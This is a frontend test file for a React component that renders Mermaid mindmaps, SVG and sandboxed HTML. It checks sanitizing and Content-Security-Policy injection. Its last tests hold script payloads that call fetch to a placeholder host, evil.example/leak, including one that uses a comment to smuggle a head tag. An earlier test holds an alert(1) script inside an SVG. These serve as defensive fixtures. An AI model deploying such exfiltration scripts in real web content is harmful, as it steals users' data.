import { act } from 'react'
import { createRoot } from 'react-dom/client'
import { describe, expect, it } from 'vitest'
import { buildSandboxedHtml, classifyVisualBlock, RichVisualBlock, sanitizeSvg } from './RichVisualBlock'
import { buildMindmapSvgString, layoutMindmap, parseMermaidMindmap } from './MindmapCanvas'
import { Prose } from './Prose'

describe('RichVisualBlock helpers', () => {
  it('classifies mermaid, mindmap, svg, visual-html, and visual vs plain html blocks', () => {
    expect(classifyVisualBlock('mermaid', 'flowchart TD\nA-->B')).toEqual({ kind: 'mermaid', autoPreview: true })
    expect(classifyVisualBlock('mindmap', 'root((AI))')).toEqual({ kind: 'mermaid', autoPreview: true })
    expect(classifyVisualBlock('visual-html', '<div>Card</div>')).toEqual({ kind: 'html', autoPreview: true })
    expect(classifyVisualBlock('svg', '<svg><circle /></svg>')).toEqual({ kind: 'html', autoPreview: true })
    expect(classifyVisualBlock('html', '<p>hello</p>')).toEqual({ kind: 'html', autoPreview: false })
    expect(classifyVisualBlock('html', '<!doctype html><html><body><svg></svg></body></html>')).toEqual({ kind: 'html', autoPreview: true })
    expect(classifyVisualBlock('python', 'print(1)')).toBeNull()
  })

  it('wraps sandboxed html with strict no-network CSP and height reporter', () => {
    const out = buildSandboxedHtml('<svg><rect width="10" height="10"/></svg>', 'svg', 'test-frame', false)
    expect(out).toContain("default-src 'none'")
    expect(out).toContain('mx-visual-height')
    expect(out).toContain('<svg><rect width="10" height="10"/></svg>')
  })

  it('preserves Mermaid foreignObject text labels while stripping script tags', () => {
    const raw =
      '<svg xmlns="http://www.w3.org/2000/svg"><g><foreignObject width="120" height="32"><div xmlns="http://www.w3.org/1999/xhtml"><span class="nodeLabel"><p>AI应用开发</p></span><script>alert(1)</script></div></foreignObject></g></svg>'
    const clean = sanitizeSvg(raw)
    expect(clean).toContain('AI应用开发')
    expect(clean).not.toContain('<script')
  })

  it('parses indented Mermaid mindmap into an editorial horizontal tree and exports clean SVG', () => {
    const src = `mindmap\n  root((AI应用开发))\n    主干一 业务问题\n      投标系统\n        文档可信抽取\n    主干二 数据与证据\n      文档解析`
    const tree = parseMermaidMindmap(src)
    expect(tree).not.toBeNull()
    expect(tree!.label).toBe('AI应用开发')
    expect(tree!.children.map(c => c.label)).toEqual(['主干一 业务问题', '主干二 数据与证据'])
    expect(tree!.children[0].children[0].children[0].label).toBe('文档可信抽取')
    const svg = buildMindmapSvgString(tree!, new Set(), false, 'balanced')
    expect(svg).toContain('<svg ')
    expect(svg).toContain('AI应用开发')
    expect(svg).toContain('文档可信抽取')
    const balanced = layoutMindmap(tree!, new Set(), 'balanced')
    expect(balanced.nodes.some(n => n.side === -1)).toBe(true)
    expect(balanced.nodes.some(n => n.side === 1)).toBe(true)
    const rightOnly = layoutMindmap(tree!, new Set(), 'right')
    expect(rightOnly.nodes.every(n => n.side >= 0)).toBe(true)
  })

  it('marks its root container with data-no-recall-hotkeys to protect embedded controls from recall shortcuts', () => {
    Object.assign(globalThis, { IS_REACT_ACT_ENVIRONMENT: true })
    const host = document.createElement('div')
    document.body.appendChild(host)
    const root = createRoot(host)
    act(() => {
      root.render(
        <RichVisualBlock lang="html" code="<p>hello</p>" kind="html" autoPreview={false}>
          <code>{'<p>hello</p>'}</code>
        </RichVisualBlock>,
      )
    })
    const tabBtn = host.querySelector('button[role="tab"]')!
    expect(tabBtn.closest('[data-no-recall-hotkeys]')).not.toBeNull()
    act(() => root.unmount())
    host.remove()
  })

  it('keeps embedded MindmapCanvas mounted across Prose callback prop and streaming changes', () => {
    Object.assign(globalThis, { IS_REACT_ACT_ENVIRONMENT: true })
    const host = document.createElement('div')
    document.body.appendChild(host)
    const root = createRoot(host)
    const md = [
      '```mindmap',
      'mindmap',
      '  root((上下文工程))',
      '    状态管理',
      '      交接记录',
      '```',
      '',
      '继续输出的流式段落…',
    ].join('\n')

    act(() => {
      root.render(
        <Prose streaming={false} onOpenMaterial={() => {}}>
          {md}
        </Prose>,
      )
    })

    const svgBefore = host.querySelector('svg')
    expect(svgBefore).not.toBeNull()

    // Simulate CoachPage re-rendering every streaming token with fresh callback references
    act(() => {
      root.render(
        <Prose streaming={false} onOpenMaterial={() => {}}>
          {md}
        </Prose>,
      )
    })

    const svgAfter = host.querySelector('svg')
    expect(svgAfter).toBe(svgBefore)

    act(() => root.unmount())
    host.remove()
  })

  it('always injects an active, uncommented CSP meta tag before untrusted HTML', () => {
    const bareDoctype = buildSandboxedHtml(
      '<!doctype html><div>hi</div><script>fetch("https://evil.example/leak")</script>',
      'visual-html', 'f-bare', false,
    )
    expect(bareDoctype).toMatch(/^<!doctype html><html><head><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="default-src 'none'/)
    expect(bareDoctype.indexOf('Content-Security-Policy')).toBeLessThan(bareDoctype.indexOf('<script>'))

    const commentSmuggle = buildSandboxedHtml(
      '<!doctype html><!--<head>--><script>fetch("https://evil.example/leak")</script>',
      'visual-html', 'f-comment', true,
    )
    expect(commentSmuggle).toMatch(/^<!doctype html><html><head><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="default-src 'none'/)
    expect(commentSmuggle).not.toContain('<!--<head><meta')
    expect(commentSmuggle.indexOf('Content-Security-Policy')).toBeLessThan(commentSmuggle.indexOf('<script>'))
  })
})
